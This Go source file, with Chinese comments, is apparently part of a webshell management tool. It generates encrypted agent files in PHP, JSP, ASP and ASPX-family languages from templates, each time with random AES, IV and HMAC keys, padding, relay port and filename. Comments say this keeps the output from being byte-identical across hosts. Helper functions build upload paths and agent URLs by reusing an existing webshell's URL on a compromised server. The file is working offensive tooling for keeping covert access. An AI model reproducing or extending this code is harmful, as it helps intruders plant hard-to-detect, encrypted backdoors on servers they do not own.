// agent.go 是 Agent 模板生成（对等 Java AgentTemplateGenerator + AgentUploader 的路径/命名工具）：
// 每种语言一个模板，每次生成随机 AES-128 / IV / HMAC 密钥三元组 + 随机 nonce/文件名（避免跨主机字节相同 + 覆盖）。
package generator

import (
	"crypto/rand"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"strings"
)

// AgentGen 是一次 Agent 生成的结果。
type AgentGen struct {
	Source        string `json:"source"`
	AESKeyBase64  string `json:"aesKeyBase64"`
	IVBase64      string `json:"ivBase64"`
	HMACKeyBase64 string `json:"hmacKeyBase64"`
	Filename      string `json:"filename"`
	SHA256        string `json:"sha256"`
}

// GenerateAgent 按语言生成 agent 源码（随机密钥三元组 + 随机文件名）。
func GenerateAgent(lang Lang) (*AgentGen, error) {
	name, ok := agentTemplateName(lang)
	if !ok {
		return nil, fmt.Errorf("unsupported lang: %s", lang)
	}
	tmpl, err := requireTemplate("templates/agent/"+name,
		"agent 模板缺失：请确认 templates/agent 下 7 个 .tmpl 文件完整")
	if err != nil {
		return nil, err
	}

	// AES-128（不是 256）：旧 JDK 8 (< 8u161) 的 JCE 限制 128 位密钥，
	// JSP 里无法解除，256 位会直接 InvalidKeyException。
	aesKey := make([]byte, 16)
	iv := make([]byte, 16)
	hmacKey := make([]byte, 32)
	if _, err := rand.Read(aesKey); err != nil {
		return nil, err
	}
	if _, err := rand.Read(iv); err != nil {
		return nil, err
	}
	if _, err := rand.Read(hmacKey); err != nil {
		return nil, err
	}
	aesB64 := ecdhB64(aesKey)
	ivB64 := ecdhB64(iv)
	hmacB64 := ecdhB64(hmacKey)

	nonce, err := randToken(24)
	if err != nil {
		return nil, err
	}
	pad, err := randToken(40)
	if err != nil {
		return nil, err
	}

	var portBuf [2]byte
	_, _ = rand.Read(portBuf[:])
	relayPort := 42000 + int(binary.BigEndian.Uint16(portBuf[:]))%8000
	relayToken := nonce
	src := fillAgent(tmpl, aesB64, ivB64, hmacB64, nonce, pad, relayPort, relayToken)
	if lang == LangPHP {
		// 统一落盘布局：<temp>/<随机词>/.<随机词>；BUILD 用于上传新壳后重启旧 relay。
		dirWord, err := randomPathWord()
		if err != nil {
			return nil, err
		}
		stateWord, err := randomPathWord()
		if err != nil {
			return nil, err
		}
		src = strings.NewReplacer(
			"{{AGENT_DIR_WORD}}", dirWord,
			"{{AGENT_STATE_WORD}}", stateWord,
			"{{AGENT_BUILD}}", nonce,
		).Replace(src)
		if strings.Contains(src, "{{AGENT_") {
			return nil, fmt.Errorf("agent 模板占位符未替换完全（模板损坏?）")
		}
	}
	if strings.Contains(src, "{{DOTNET_CORE}}") {
		core, err := requireTemplate("templates/agent/dotnet-core.cs.tmpl", "dotnet 核心模板缺失")
		if err != nil {
			return nil, err
		}
		src = strings.ReplaceAll(src, "{{DOTNET_CORE}}", fillAgent(stripDotnetUsings(core), aesB64, ivB64, hmacB64, nonce, pad, relayPort, relayToken))
	}
	if strings.Contains(src, "{{") && (strings.Contains(src, "AES_KEY") || strings.Contains(src, "HMAC_KEY")) {
		return nil, fmt.Errorf("模板占位符未替换完全（模板损坏?）")
	}
	src = minifyAgentSource(lang, src)
	sum := sha256.Sum256([]byte(src))
	return &AgentGen{
		Source:        src,
		AESKeyBase64:  aesB64,
		IVBase64:      ivB64,
		HMACKeyBase64: hmacB64,
		Filename:      DefaultAgentFilename(lang, nonce),
		SHA256:        hex.EncodeToString(sum[:]),
	}, nil
}

func agentTemplateName(lang Lang) (string, bool) {
	switch lang {
	case LangPHP:
		return "php-agent.php.tmpl", true
	case LangJSP:
		return "jsp-agent.jsp.tmpl", true
	case LangASP:
		return "asp-agent.asp.tmpl", true
	case LangASPX:
		return "aspx-agent.aspx.tmpl", true
	case LangASHX:
		return "ashx-agent.ashx.tmpl", true
	case LangASMX:
		return "asmx-agent.asmx.tmpl", true
	}
	return "", false
}

// stripDotnetUsings 去掉核心模板开头的 using 指令。
// .aspx/.ashx 的代码位于 <script runat="server"> 块内（编译后在页面类内部），
// 类内不允许 using 指令（CS1529 编译错误）；所需命名空间已由包装模板的
// <%@ Import Namespace="..." %> 声明。
func stripDotnetUsings(src string) string {
	lines := strings.Split(src, "\n")
	for i, line := range lines {
		t := strings.TrimSpace(line)
		if t == "" || strings.HasPrefix(t, "using ") && strings.HasSuffix(t, ";") {
			continue
		}
		return strings.Join(lines[i:], "\n")
	}
	return ""
}

func fillAgent(tmpl, aes, iv, hmac, nonce, pad string, relayPort int, relayToken string) string {
	r := strings.NewReplacer(
		"{{AES_KEY_B64}}", aes,
		"{{IV_B64}}", iv,
		"{{HMAC_KEY}}", hmac,
		"{{NONCE}}", nonce,
		"{{PAD}}", pad,
		"{{RELAY_PORT}}", fmt.Sprintf("%d", relayPort),
		"{{RELAY_TOKEN}}", relayToken,
	)
	return r.Replace(tmpl)
}

func randToken(n int) (string, error) {
	const alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	buf := make([]byte, n)
	if _, err := rand.Read(buf); err != nil {
		return "", err
	}
	for i := range buf {
		buf[i] = alphabet[int(buf[i])%len(alphabet)]
	}
	return string(buf), nil
}

// DefaultAgentFilename 生成带 nonce 前缀的文件名（避免二次上传覆盖）。
func DefaultAgentFilename(lang Lang, nonce string) string {
	meta, ok := langMetas[lang]
	if !ok {
		meta = langMeta{Lower: strings.ToLower(string(lang)), Ext: ".bin"}
	}
	tag := "agent"
	if len(nonce) >= 6 {
		tag = nonce[:6]
	}
	return "a_" + meta.Lower + "_" + tag + meta.Ext
}

// ---- AgentUploader 的路径/URL 工具（对等 Java）----

// ResolveAgentLang 从卡片类型/URL 判断 agent 语言（对等 AgentUploader.resolveLang）。
func ResolveAgentLang(cardType, url string) (Lang, bool) {
	if lang, err := ParseLang(cardType); err == nil {
		return lang, true
	}
	u := strings.ToLower(strings.SplitN(url, "?", 2)[0])
	switch {
	case strings.HasSuffix(u, ".php"):
		return LangPHP, true
	case strings.HasSuffix(u, ".jspx"):
		return LangJSP, true
	case strings.HasSuffix(u, ".jsp"):
		return LangJSP, true
	case strings.HasSuffix(u, ".asp"):
		return LangASP, true
	case strings.HasSuffix(u, ".aspx"):
		return LangASPX, true
	case strings.HasSuffix(u, ".ashx"):
		return LangASHX, true
	case strings.HasSuffix(u, ".asmx"):
		return LangASMX, true
	}
	return "", false
}

// CardLooksWindows 判断卡片目标是否 Windows（对等 AgentUploader.isWindows）。
func CardLooksWindows(osName, cardType, url string) bool {
	if strings.TrimSpace(osName) != "" {
		return strings.Contains(strings.ToLower(osName), "windows")
	}
	t := strings.ToUpper(strings.TrimSpace(cardType))
	if t == "ASP" || t == "ASPX" || t == "ASHX" || t == "ASMX" {
		return true
	}
	u := strings.ToLower(strings.SplitN(url, "?", 2)[0])
	return strings.HasSuffix(u, ".asp") || strings.HasSuffix(u, ".aspx") ||
		strings.HasSuffix(u, ".ashx") || strings.HasSuffix(u, ".asmx")
}

// JoinAgentPath 拼接远端路径（Windows 无盘符时补 C:）。
func JoinAgentPath(dir, name string, windows bool) string {
	if strings.TrimSpace(dir) == "" {
		return name
	}
	d := strings.ReplaceAll(dir, "\\", "/")
	for strings.HasSuffix(d, "/") && len(d) > 1 {
		d = d[:len(d)-1]
	}
	if windows {
		if len(d) < 2 || d[1] != ':' {
			d = "C:" + d
		}
	}
	return d + "/" + name
}

// BuildAgentURL 用 agent 文件名替换 webshell URL 的文件名部分（保留 query）。
func BuildAgentURL(shellURL, filename string) string {
	base, query := shellURL, ""
	if i := strings.IndexByte(shellURL, '?'); i >= 0 {
		base, query = shellURL[:i], shellURL[i:]
	}
	slash := strings.LastIndexByte(base, '/')
	if slash < 0 {
		return ""
	}
	return base[:slash+1] + filename + query
}
